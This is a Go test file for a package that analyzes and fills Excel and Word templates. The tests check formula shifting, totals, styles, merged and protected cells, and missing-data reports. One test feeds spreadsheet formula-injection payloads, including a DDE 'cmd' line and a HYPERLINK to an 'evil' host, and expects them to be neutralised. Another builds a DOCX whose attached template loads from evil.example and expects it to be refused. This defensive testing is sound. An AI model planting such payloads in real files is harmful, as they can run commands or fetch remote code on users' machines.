package doctemplate

import (
	"archive/zip"
	"bytes"
	"fmt"
	"strings"
	"testing"

	"github.com/xuri/excelize/v2"
)

// reconciliation builds the kind of template a finance team already has: a label cell, a table with a header row,
// two sample rows, a formula column and a totals row, with styles on the amounts.
func reconciliation(t *testing.T, mutate func(f *excelize.File)) []byte {
	t.Helper()
	f := excelize.NewFile()
	sh := "Conciliación"
	_ = f.SetSheetName("Sheet1", sh)
	money, _ := f.NewStyle(&excelize.Style{NumFmt: 4, Font: &excelize.Font{Bold: true}})
	_ = f.SetCellStr(sh, "A1", "Cliente:")
	for i, h := range []string{"Fecha", "Concepto", "Importe", "IVA"} {
		c, _ := excelize.CoordinatesToCellName(i+1, 3)
		_ = f.SetCellStr(sh, c, h)
	}
	for r := 4; r <= 5; r++ {
		_ = f.SetCellStr(sh, fmt.Sprintf("A%d", r), "2026-01-01")
		_ = f.SetCellStr(sh, fmt.Sprintf("B%d", r), "ejemplo")
		_ = f.SetCellFloat(sh, fmt.Sprintf("C%d", r), 100, -1, 64)
		_ = f.SetCellStyle(sh, fmt.Sprintf("C%d", r), fmt.Sprintf("C%d", r), money)
		_ = f.SetCellFormula(sh, fmt.Sprintf("D%d", r), fmt.Sprintf("C%d*0.16", r))
	}
	_ = f.SetCellStr(sh, "A6", "Total")
	_ = f.SetCellFormula(sh, "C6", "SUM(C4:C5)")
	if mutate != nil {
		mutate(f)
	}
	var b bytes.Buffer
	if err := f.Write(&b); err != nil {
		t.Fatal(err)
	}
	return b.Bytes()
}

func confirmed(t *testing.T, data []byte) Mapping {
	t.Helper()
	a, err := Analyze("conciliacion.xlsx", data)
	if err != nil {
		t.Fatal(err)
	}
	return SuggestMapping(a)
}

func TestXLSXAnalyzeLearnsTheStructure(t *testing.T) {
	data := reconciliation(t, nil)
	a, err := Analyze("conciliacion.xlsx", data)
	if err != nil {
		t.Fatal(err)
	}
	s := a.Sheets[0]
	if s.HeaderRow != 3 || s.FirstDataRow != 4 || s.LastDataRow != 5 || s.TotalRow != 6 {
		t.Fatalf("structure: header %d data %d-%d total %d", s.HeaderRow, s.FirstDataRow, s.LastDataRow, s.TotalRow)
	}
	kinds := map[string]string{}
	for _, c := range s.Columns {
		kinds[c.Header] = c.Kind
	}
	if kinds["Importe"] != "number" && kinds["Importe"] != "currency" || kinds["IVA"] != "formula" {
		t.Fatalf("kinds: %v", kinds)
	}
	if s.Formulas != 3 {
		t.Fatalf("formulas = %d, want 3", s.Formulas)
	}
	if len(s.Cells) != 1 || s.Cells[0].Cell != "B1" || s.Cells[0].Field != "cliente" {
		t.Fatalf("label cell guess: %+v", s.Cells)
	}
	m := SuggestMapping(a)
	if len(m.Sheets) != 1 || m.Sheets[0].Columns[3].Field != "" || m.Sheets[0].Columns[2].Field != "importe" {
		t.Fatalf("suggested mapping: %+v", m.Sheets)
	}
}

func rows(n int) []map[string]any {
	var out []map[string]any
	for i := 0; i < n; i++ {
		out = append(out, map[string]any{"fecha": "2026-02-0" + fmt.Sprint(i%9+1), "concepto": fmt.Sprintf("pago %d", i+1), "importe": float64(10 * (i + 1))})
	}
	return out
}

func TestXLSXFillKeepsFormulasStylesAndGrowsTotals(t *testing.T) {
	data := reconciliation(t, nil)
	m := confirmed(t, data)
	out, rep, err := Fill(FormatXLSX, data, m, FillInput{Values: map[string]any{"cliente": "Acme SA"}, Tables: map[string][]map[string]any{m.Sheets[0].Table: rows(5)}})
	if err != nil || rep.Errors() > 0 {
		t.Fatalf("fill: %v %s", err, rep.Summary())
	}
	f, err := excelize.OpenReader(bytes.NewReader(out))
	if err != nil {
		t.Fatal(err)
	}
	sh := "Conciliación"
	if v, _ := f.GetCellValue(sh, "B1"); v != "Acme SA" {
		t.Fatalf("B1 = %q", v)
	}
	// 5 rows now sit at 4..8, the totals row moved to 9 and its SUM follows
	if v, _ := f.GetCellValue(sh, "B8"); v != "pago 5" {
		t.Fatalf("B8 = %q", v)
	}
	if v, _ := f.GetCellValue(sh, "A9"); v != "Total" {
		t.Fatalf("A9 = %q", v)
	}
	if fm, _ := f.GetCellFormula(sh, "C9"); fm != "SUM(C4:C8)" {
		t.Fatalf("total formula = %q", fm)
	}
	for r := 4; r <= 8; r++ { // every row has the IVA formula of its own row
		want := fmt.Sprintf("C%d*0.16", r)
		if fm, _ := f.GetCellFormula(sh, fmt.Sprintf("D%d", r)); fm != want {
			t.Fatalf("D%d = %q, want %q", r, fm, want)
		}
	}
	s4, _ := f.GetCellStyle(sh, "C4")
	s8, _ := f.GetCellStyle(sh, "C8")
	if s4 == 0 || s4 != s8 {
		t.Fatalf("styles: C4=%d C8=%d", s4, s8)
	}
	if !strings.Contains(rep.Summary(), "ejemplo") && rep.Errors() != 0 {
		t.Fatal("unexpected")
	}
}

func TestXLSXFillShrinksAndReportsMissingData(t *testing.T) {
	data := reconciliation(t, nil)
	m := confirmed(t, data)
	m.Sheets[0].Columns[2].Required = true
	one := []map[string]any{{"fecha": "2026-03-01", "concepto": "uno", "importe": 7.5}}
	out, rep, _ := Fill(FormatXLSX, data, m, FillInput{Tables: map[string][]map[string]any{m.Sheets[0].Table: one}})
	if rep.Errors() != 0 {
		t.Fatalf("%s", rep.Summary())
	}
	f, _ := excelize.OpenReader(bytes.NewReader(out))
	if fm, _ := f.GetCellFormula("Conciliación", "C5"); fm != "SUM(C4:C4)" && fm != "SUM(C4)" {
		t.Fatalf("total after shrinking = %q", fm)
	}
	bad := []map[string]any{{"fecha": "2026-03-01", "concepto": "uno"}, {"fecha": "2026-03-02", "concepto": "dos", "importe": "abc"}}
	out, rep, _ = Fill(FormatXLSX, data, m, FillInput{Tables: map[string][]map[string]any{m.Sheets[0].Table: bad}})
	if out != nil || rep.Errors() < 2 {
		t.Fatalf("expected errors, got %s", rep.Summary())
	}
	if !strings.Contains(rep.Summary(), "Columna «Importe» sin dato en la fila 1") {
		t.Fatalf("report: %s", rep.Summary())
	}
	// every line of the report also travels as a key plus its values, for the screens to word it in the person's language
	for _, it := range rep.Items {
		if it.Key == "" {
			t.Errorf("item %s has no key", it.Code)
		}
		if it.Key == "required_missing4" && (len(it.Args) != 3 || it.Args[0] != "Importe") {
			t.Errorf("args of %s: %v", it.Key, it.Args)
		}
	}
}

func TestXLSXFormulaColumnIsKeptUnlessConfirmed(t *testing.T) {
	data := reconciliation(t, nil)
	m := confirmed(t, data)
	m.Sheets[0].Columns[3].Field = "iva" // the person points the formula column at a field
	in := FillInput{Tables: map[string][]map[string]any{m.Sheets[0].Table: {{"fecha": "2026-01-01", "concepto": "x", "importe": 100, "iva": 99}}}}
	out, rep, _ := Fill(FormatXLSX, data, m, in)
	f, _ := excelize.OpenReader(bytes.NewReader(out))
	if fm, _ := f.GetCellFormula("Conciliación", "D4"); fm == "" {
		t.Fatal("the template formula was replaced without being confirmed")
	}
	if !strings.Contains(rep.Summary(), "tiene una fórmula de la plantilla") {
		t.Fatalf("report: %s", rep.Summary())
	}
	m.Sheets[0].Columns[3].Overwrite = true
	m.Sheets[0].Columns[3].Type = "number"
	out, rep, _ = Fill(FormatXLSX, data, m, in)
	f, _ = excelize.OpenReader(bytes.NewReader(out))
	if fm, _ := f.GetCellFormula("Conciliación", "D4"); fm != "" {
		t.Fatalf("formula still there: %q", fm)
	}
	if !strings.Contains(rep.Summary(), "Fórmula reemplazada") {
		t.Fatalf("report: %s", rep.Summary())
	}
}

func TestXLSXFormulaInjectionIsNeutralised(t *testing.T) {
	data := reconciliation(t, nil)
	m := confirmed(t, data)
	evil := []string{`=HYPERLINK("http://evil","x")`, `+cmd|' /C calc'!A0`, `-2+3`, `@SUM(1+1)`, "\t=1+1", `＝1+1`}
	var rs []map[string]any
	for _, e := range evil {
		rs = append(rs, map[string]any{"fecha": "2026-01-01", "concepto": e, "importe": 1})
	}
	out, rep, _ := Fill(FormatXLSX, data, m, FillInput{Values: map[string]any{"cliente": "=1+1"}, Tables: map[string][]map[string]any{m.Sheets[0].Table: rs}})
	if rep.Errors() != 0 {
		t.Fatal(rep.Summary())
	}
	f, _ := excelize.OpenReader(bytes.NewReader(out))
	for i := range evil {
		cell := fmt.Sprintf("B%d", 4+i)
		v, _ := f.GetCellValue("Conciliación", cell)
		if !strings.HasPrefix(v, "'") {
			t.Fatalf("%s = %q: not protected", cell, v)
		}
		if fm, _ := f.GetCellFormula("Conciliación", cell); fm != "" {
			t.Fatalf("%s became a formula: %q", cell, fm)
		}
	}
	if v, _ := f.GetCellValue("Conciliación", "B1"); !strings.HasPrefix(v, "'") {
		t.Fatalf("B1 = %q", v)
	}
	if !strings.Contains(rep.Summary(), "fórmula") {
		t.Fatalf("report should say it: %s", rep.Summary())
	}
}

func TestMacroAndUnsafeFilesAreRefused(t *testing.T) {
	data := reconciliation(t, nil)
	if _, err := Analyze("modelo.xlsm", data); !IsRefused(err) || !strings.Contains(err.Error(), "macros") {
		t.Fatalf(".xlsm: %v", err)
	}
	if _, err := Analyze("carta.docm", data); !IsRefused(err) {
		t.Fatalf(".docm: %v", err)
	}
	// a file that says .xlsx but carries a vbaProject
	zr, _ := zip.NewReader(bytes.NewReader(data), int64(len(data)))
	var b bytes.Buffer
	zw := zip.NewWriter(&b)
	for _, f := range zr.File {
		w, _ := zw.Create(f.Name)
		rc, _ := f.Open()
		buf := new(bytes.Buffer)
		buf.ReadFrom(rc)
		rc.Close()
		w.Write(buf.Bytes())
	}
	w, _ := zw.Create("xl/vbaProject.bin")
	w.Write([]byte("MZ"))
	zw.Close()
	if _, err := Analyze("modelo.xlsx", b.Bytes()); !IsRefused(err) || !strings.Contains(err.Error(), "macros") {
		t.Fatalf("hidden vbaProject: %v", err)
	}
	if _, err := Analyze("x.xlsx", []byte{0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1, 0, 0}); !IsRefused(err) || !strings.Contains(err.Error(), "contraseña") {
		t.Fatalf("encrypted: %v", err)
	}
	if _, err := Analyze("x.xlsx", []byte("not a zip")); !IsRefused(err) {
		t.Fatalf("garbage: %v", err)
	}
	if _, err := Analyze("x.pdf", data); !IsRefused(err) {
		t.Fatalf("pdf: %v", err)
	}
	// Word that loads a remote template
	var d bytes.Buffer
	dz := zip.NewWriter(&d)
	w, _ = dz.Create("[Content_Types].xml")
	w.Write([]byte(`<Types/>`))
	w, _ = dz.Create("word/document.xml")
	w.Write([]byte(`<w:document/>`))
	w, _ = dz.Create("word/_rels/settings.xml.rels")
	w.Write([]byte(`<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/></Relationships>`))
	dz.Close()
	if _, err := Analyze("c.docx", d.Bytes()); !IsRefused(err) || !strings.Contains(err.Error(), "externa") {
		t.Fatalf("attached template: %v", err)
	}
}

func TestMergedHiddenAndProtectedAreReported(t *testing.T) {
	data := reconciliation(t, func(f *excelize.File) {
		_, _ = f.NewSheet("Oculta")
		_ = f.SetSheetVisible("Oculta", false)
		_ = f.MergeCell("Conciliación", "E1", "G1")
	})
	a, err := Analyze("c.xlsx", data)
	if err != nil {
		t.Fatal(err)
	}
	var hidden, merged bool
	for _, s := range a.Sheets {
		hidden = hidden || (s.Name == "Oculta" && s.Hidden)
		merged = merged || len(s.Merged) == 1
	}
	if !hidden || !merged {
		t.Fatalf("hidden=%v merged=%v %+v", hidden, merged, a.Sheets)
	}
	m := confirmed(t, data)
	for _, s := range m.Sheets {
		if s.Sheet == "Oculta" {
			t.Fatal("a hidden sheet must not be in the suggested mapping")
		}
	}
	// writing into the non-corner cell of a merged range is refused
	m.Cells = append(m.Cells, CellMap{Sheet: "Conciliación", Cell: "F1", Field: "nota", Type: "text"})
	out, rep, _ := Fill(FormatXLSX, data, m, FillInput{Values: map[string]any{"nota": "x"}})
	if out != nil || !strings.Contains(rep.Summary(), "combinada") {
		t.Fatalf("merged: %s", rep.Summary())
	}
	// protected sheet: a locked cell is refused
	prot := reconciliation(t, func(f *excelize.File) {
		_ = f.ProtectSheet("Conciliación", &excelize.SheetProtectionOptions{Password: "x", EditScenarios: false})
	})
	pm := confirmed(t, prot)
	_, rep, _ = Fill(FormatXLSX, prot, pm, FillInput{Values: map[string]any{"cliente": "A"}})
	if !strings.Contains(rep.Summary(), "protegida") {
		t.Fatalf("protected: %s", rep.Summary())
	}
}

func TestHeaderChangedIsReportedBeforeWriting(t *testing.T) {
	data := reconciliation(t, nil)
	m := confirmed(t, data)
	changed := reconciliation(t, func(f *excelize.File) { _ = f.SetCellStr("Conciliación", "C3", "Monto neto") })
	out, rep, _ := Fill(FormatXLSX, changed, m, FillInput{Tables: map[string][]map[string]any{m.Sheets[0].Table: rows(1)}})
	if out != nil || !strings.Contains(rep.Summary(), "cambió") {
		t.Fatalf("%s", rep.Summary())
	}
}

func TestBigTemplateDoesNotBreakIt(t *testing.T) {
	data := reconciliation(t, func(f *excelize.File) {
		sh := "Conciliación"
		_ = f.RemoveRow(sh, 6) // no totals row: 50k rows of data
		for r := 6; r <= 50000; r++ {
			_ = f.SetCellStr(sh, fmt.Sprintf("A%d", r), "2026-01-01")
			_ = f.SetCellStr(sh, fmt.Sprintf("B%d", r), "x")
			_ = f.SetCellFloat(sh, fmt.Sprintf("C%d", r), float64(r), -1, 64)
		}
	})
	a, err := Analyze("grande.xlsx", data)
	if err != nil {
		t.Fatal(err)
	}
	if s := a.Sheets[0]; s.LastDataRow != 50000 || s.Rows != 50000 {
		t.Fatalf("big sheet: last data %d rows %d", s.LastDataRow, s.Rows)
	}
	m := SuggestMapping(a)
	out, rep, err := Fill(FormatXLSX, data, m, FillInput{Tables: map[string][]map[string]any{m.Sheets[0].Table: rows(3)}})
	if err != nil || rep.Errors() != 0 {
		t.Fatalf("%v %s", err, rep.Summary())
	}
	f, _ := excelize.OpenReader(bytes.NewReader(out))
	for _, c := range []string{"B7", "B100", "B50000"} {
		if v, _ := f.GetCellValue("Conciliación", c); v != "" {
			t.Fatalf("an example row was left behind: %s = %q", c, v)
		}
	}
	if v, _ := f.GetCellValue("Conciliación", "B6"); v != "pago 3" {
		t.Fatalf("B6 = %q", v)
	}
	if _, rep, _ := Fill(FormatXLSX, data, m, FillInput{Tables: map[string][]map[string]any{m.Sheets[0].Table: rows(MaxFillRows + 1)}}); rep.Errors() == 0 {
		t.Fatal("more rows than the limit must be refused")
	}
}

func TestShiftFormula(t *testing.T) {
	for in, want := range map[string]string{
		"C4*0.16":         "C7*0.16",
		"SUM($A$1:A4)":    "SUM($A$1:A7)",
		"LOG10(B4)+B$4":   "LOG10(B7)+B$4",
		`IF(A4="A4",1,0)`: `IF(A7="A4",1,0)`,
		"Hoja2!B4+$C4":    "Hoja2!B7+$C7",
	} {
		if got := shiftFormula(in, 3); got != want {
			t.Errorf("shift(%q) = %q, want %q", in, got, want)
		}
	}
}

// ---- docx ----

func docxFile(t *testing.T, doc, header string) []byte {
	t.Helper()
	var b bytes.Buffer
	zw := zip.NewWriter(&b)
	add := func(name, body string) {
		w, _ := zw.Create(name)
		w.Write([]byte(body))
	}
	add("[Content_Types].xml", `<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/></Types>`)
	add("word/document.xml", `<?xml version="1.0"?><w:document xmlns:w="w"><w:body>`+doc+`</w:body></w:document>`)
	add("word/styles.xml", `<w:styles xmlns:w="w"><w:style w:styleId="Heading1"/></w:styles>`)
	add("word/numbering.xml", `<w:numbering xmlns:w="w"/>`)
	if header != "" {
		add("word/header1.xml", `<w:hdr xmlns:w="w">`+header+`</w:hdr>`)
	}
	zw.Close()
	return b.Bytes()
}

func TestDOCXFillsSplitRunsHeadersTablesControlsAndBookmarks(t *testing.T) {
	doc := `<w:p><w:pPr><w:pStyle w:val="Heading1"/><w:numPr><w:ilvl w:val="0"/></w:numPr></w:pPr><w:r><w:rPr><w:b/></w:rPr><w:t>Estimado </w:t></w:r><w:r><w:t>{{nom</w:t></w:r><w:r><w:t>bre}},</w:t></w:r></w:p>` +
		`<w:p><w:r><w:t>Salario: {{salario}} desde {{fecha_inicio}}</w:t></w:r></w:p>` +
		`<w:tbl><w:tr><w:tc><w:p><w:r><w:t>Concepto</w:t></w:r></w:p></w:tc></w:tr><w:tr><w:tc><w:p><w:r><w:t>{{partidas.concepto}}</w:t></w:r></w:p></w:tc><w:tc><w:p><w:r><w:t>{{partidas.monto}}</w:t></w:r></w:p></w:tc></w:tr></w:tbl>` +
		`<w:sdt><w:sdtPr><w:alias w:val="Puesto"/><w:tag w:val="puesto"/><w:showingPlcHdr/></w:sdtPr><w:sdtContent><w:p><w:r><w:t>Haga clic aquí</w:t></w:r></w:p></w:sdtContent></w:sdt>` +
		`<w:p><w:bookmarkStart w:id="7" w:name="firma"/><w:bookmarkEnd w:id="7"/></w:p>` +
		`<w:p><w:r><w:t>Notas: {{notas}}</w:t></w:r></w:p>`
	data := docxFile(t, doc, `<w:p><w:r><w:t>Carta para {{nombre}} - </w:t></w:r><w:r><w:t>{{sede}}</w:t></w:r></w:p>`)
	a, err := Analyze("oferta.docx", data)
	if err != nil {
		t.Fatal(err)
	}
	d := a.Docx
	if strings.Join(d.Placeholders, ",") != "fecha_inicio,nombre,notas,salario,sede" || strings.Join(d.TableFields, ",") != "partidas.concepto,partidas.monto" ||
		strings.Join(d.Controls, ",") != "puesto" || strings.Join(d.Bookmarks, ",") != "firma" || d.Headers != 1 || d.Tables != 1 || !d.Numbered || len(d.Styles) != 1 {
		t.Fatalf("analysis: %+v", d)
	}
	m := SuggestMapping(a)
	for i := range m.Fields {
		if m.Fields[i].Name == "notas" {
			m.Fields[i].Required = false
		}
	}
	in := FillInput{
		Values: map[string]any{"nombre": "Ana <Pérez> & Co", "salario": 45000.5, "fecha_inicio": "2027-01-15", "puesto": "Analista", "firma": "A. Pérez", "sede": "CDMX"},
		Tables: map[string][]map[string]any{"partidas": {{"concepto": "Bono", "monto": 1000}, {"concepto": "Vales", "monto": "500"}}},
	}
	out, rep, err := Fill(FormatDOCX, data, m, in)
	if err != nil || rep.Errors() != 0 {
		t.Fatalf("%v %s", err, rep.Summary())
	}
	zr, _ := zip.NewReader(bytes.NewReader(out), int64(len(out)))
	read := func(n string) string {
		for _, f := range zr.File {
			if f.Name == n {
				rc, _ := f.Open()
				b := new(bytes.Buffer)
				b.ReadFrom(rc)
				return b.String()
			}
		}
		return ""
	}
	x := read("word/document.xml")
	for _, want := range []string{"Ana &lt;Pérez&gt; &amp; Co", "$45,000.50", "15 de enero de 2027", "Analista", "A. Pérez", "Bono", "Vales", "$500.00", "<w:b/>", "<w:numPr>"} {
		if !strings.Contains(x, want) {
			t.Errorf("document.xml lacks %q\n%s", want, x)
		}
	}
	if strings.Contains(x, "{{") || strings.Contains(x, "Haga clic") || strings.Contains(x, "showingPlcHdr") || strings.Contains(x, "partidas.") {
		t.Errorf("leftovers:\n%s", x)
	}
	if strings.Count(x, "<w:tr>") != 3 {
		t.Errorf("rows = %d, want header + 2", strings.Count(x, "<w:tr>"))
	}
	if h := read("word/header1.xml"); !strings.Contains(h, "Ana &lt;Pérez&gt; &amp; Co") || !strings.Contains(h, "CDMX") || strings.Contains(h, "{{") {
		t.Errorf("header: %s", h)
	}
	if read("word/styles.xml") == "" || read("word/numbering.xml") == "" {
		t.Error("other parts were not copied")
	}
	// a field that is missing is an error, not a leftover {{field}}
	delete(in.Values, "salario")
	if out, rep, _ := Fill(FormatDOCX, data, m, in); out != nil || !strings.Contains(rep.Summary(), "«salario»") {
		t.Fatalf("missing field: %s", rep.Summary())
	}
}
